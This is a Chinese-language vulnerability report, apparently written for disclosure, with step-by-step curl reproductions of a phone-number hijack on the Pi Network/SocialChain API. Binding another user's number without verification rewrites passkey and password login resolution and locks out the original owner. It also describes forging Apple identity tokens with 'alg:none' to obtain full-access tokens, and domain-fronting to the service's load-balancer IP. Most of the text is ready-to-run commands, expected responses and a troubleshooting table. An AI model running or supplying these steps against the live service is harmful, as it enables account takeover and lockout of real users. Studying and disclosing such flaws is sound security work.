# SocialChain / Pi：POST /api/add_phone_number 手机号抢绑 → 认证解析被改写

base：`https://api.minepi.com/api`（等价 `https://socialchain.app/api`；LB `34.149.10.176`）
鉴权：Doorkeeper `Authorization: Bearer <full_access token>`
固定头：`Content-Type: application/json`、`w: 2`

## 前置条件

1. 任意有效 Bearer。零成本获取方式：`POST /api/users/apple`，body 内 `id_token` 用
   `{"alg":"none","kid":"<Apple 公开 kid>"}` + 空签名 + 任意 sub/email/nonce 伪造，
   返回 `credentials.access_token`，`scope=full_access`（详见 Apple identity token 未验签条目）。
2. 一个已绑定在他人账号上的 E.164 手机号。测试时用自建的两个账号互为受害方：
   - 受害方 A：`+15005550002` → profile.id=2342990829（passkey 已注册、已设密码）
   - 受害方 B：`+15005550001` → profile.id=2342990525
   - 验证者 D：自建，profile.id=2342991736
3. 传输：本机出口对 `SNI=api.minepi.com` 会 RST 时，用域前置直连 LB：
   `--resolve example.com:443:34.149.10.176` + `-H 'Host: api.minepi.com'` + `--noproxy '*'`。

## Step 0：抢绑前基线（匿名）

```bash
curl -sS --noproxy '*' -k --resolve example.com:443:34.149.10.176 \
  https://example.com/api/passkey_credentials/authenticate \
  -H 'Host: api.minepi.com' -H 'Content-Type: application/json' -H 'w: 2' \
  -d '{"phone_number":"+15005550002"}'
```

期望（原主 2342990829 的凭据）：

```json
{"challenge":"2STX8c9n6SGgOZnbs04LUJe9KfJDwv-oLgNStQnYHNA",
 "allowCredentials":[{"type":"public-key","id":"g799vAIqA7RWjz4cl32uhbR19MrOXfb8cMJdL8tqmBo"}],
 "rpId":"socialchain.app"}
```

## Step 1：抢绑（Bearer = 验证者 D）

```bash
curl -sS --noproxy '*' -k --resolve example.com:443:34.149.10.176 \
  https://example.com/api/add_phone_number \
  -H 'Host: api.minepi.com' \
  -H 'Authorization: Bearer <REDACTED>' \
  -H 'Content-Type: application/json' -H 'w: 2' \
  -d '{"phone_number":"+15005550002"}'
```

响应：

```json
{"success":true}
```

要点：请求体没有短信验证码字段，服务端也未因「该号码已属他人」返回冲突；
前端 bundle 中存在的 `already_used` 分支未被触发。

## Step 2：回读判据

### a) passkey 认证目标被清空

```bash
curl -sS --noproxy '*' -k --resolve example.com:443:34.149.10.176 \
  https://example.com/api/passkey_credentials/authenticate \
  -H 'Host: api.minepi.com' -H 'Content-Type: application/json' -H 'w: 2' \
  -d '{"phone_number":"+15005550002"}'
```

```json
{"challenge":"...","allowCredentials":[],"rpId":"socialchain.app"}
```

→ 原主的通行密钥在该号码上不再可达。

### b) 匿名 setup_password 的账号解析被切换

```bash
curl -sS --noproxy '*' -k --resolve example.com:443:34.149.10.176 \
  https://example.com/api/setup_password \
  -H 'Host: api.minepi.com' -H 'Content-Type: application/json' -H 'w: 2' \
  -d '{"phone_number":"+15005550002","email":"probe@example.com","password":"<REDACTED>"}'
```

- 抢绑前（同号）：`200`，响应内 `user.id=2342990829`（phone 注册账号、已设密码）
- 抢绑后：`400 {"error":"This user has signed up using a different method. Setting up a password is not allowed."}`
  （解析已指向 Apple 注册账号 D）

### c) 号码唯一性失效——两个账号同时占有

```
GET /api/me  (Bearer = 原主 2342990829)
→ profile.id=2342990829, phone_number_status={"exists":true,"can_amend":true,...}

GET /api/me  (Bearer = 验证者 2342991736)
→ profile.id=2342991736, phone_number_status={"exists":true,...}
```

### d) 对照：被抢绑号正确密码登录失败

```bash
curl ... https://example.com/api/password_sign_in \
  -d '{"phone_number":"+15005550001","password":"<正确密码>","host_app":"pi-browser"}'
```

→ `400 {"error":"Invalid phone number / password combination"}`

（该项受 IP 级 captcha 影响未取到未抢绑账号的成功登录样本，按观察记录、因果为推断。）

## 判据汇总

抢绑接口返回 `200 {"success":true}` 且无任何短信码/归属校验即根因；再满足 a/b/c 任一条即为
「认证归属被改写」实锤。d 为辅助观察。

## 失败排查

| 现象 | 原因 |
|---|---|
| `409` / `already_used` | 该部署已补号码唯一性校验，此路不通 |
| `401/403` | Bearer 非 Doorkeeper full_access，或缺少 `w: 2` |
| TLS 连接被 RST / 超时 | 出口对 `SNI=api.minepi.com` 重置，改用域前置（`--resolve` + `Host`） |
| passkey 返回 allowCredentials 非空 | 该号未被抢绑成功，先确认 Step1 回显 |

## 影响

任意账号可把他人手机号绑到自己名下，进而改写该号码在 passkey 认证、密码登录、
匿名 setup_password 三条链路上的账号解析：原主的手机号/通行密钥登录被顶掉（登录锁定），
号码唯一性失效（两账号同时 `exists=true`），认证归属错乱。

本次验证全部使用自建账号（2342990829 / 2342990525 / 2342991736），未对真实用户发起。
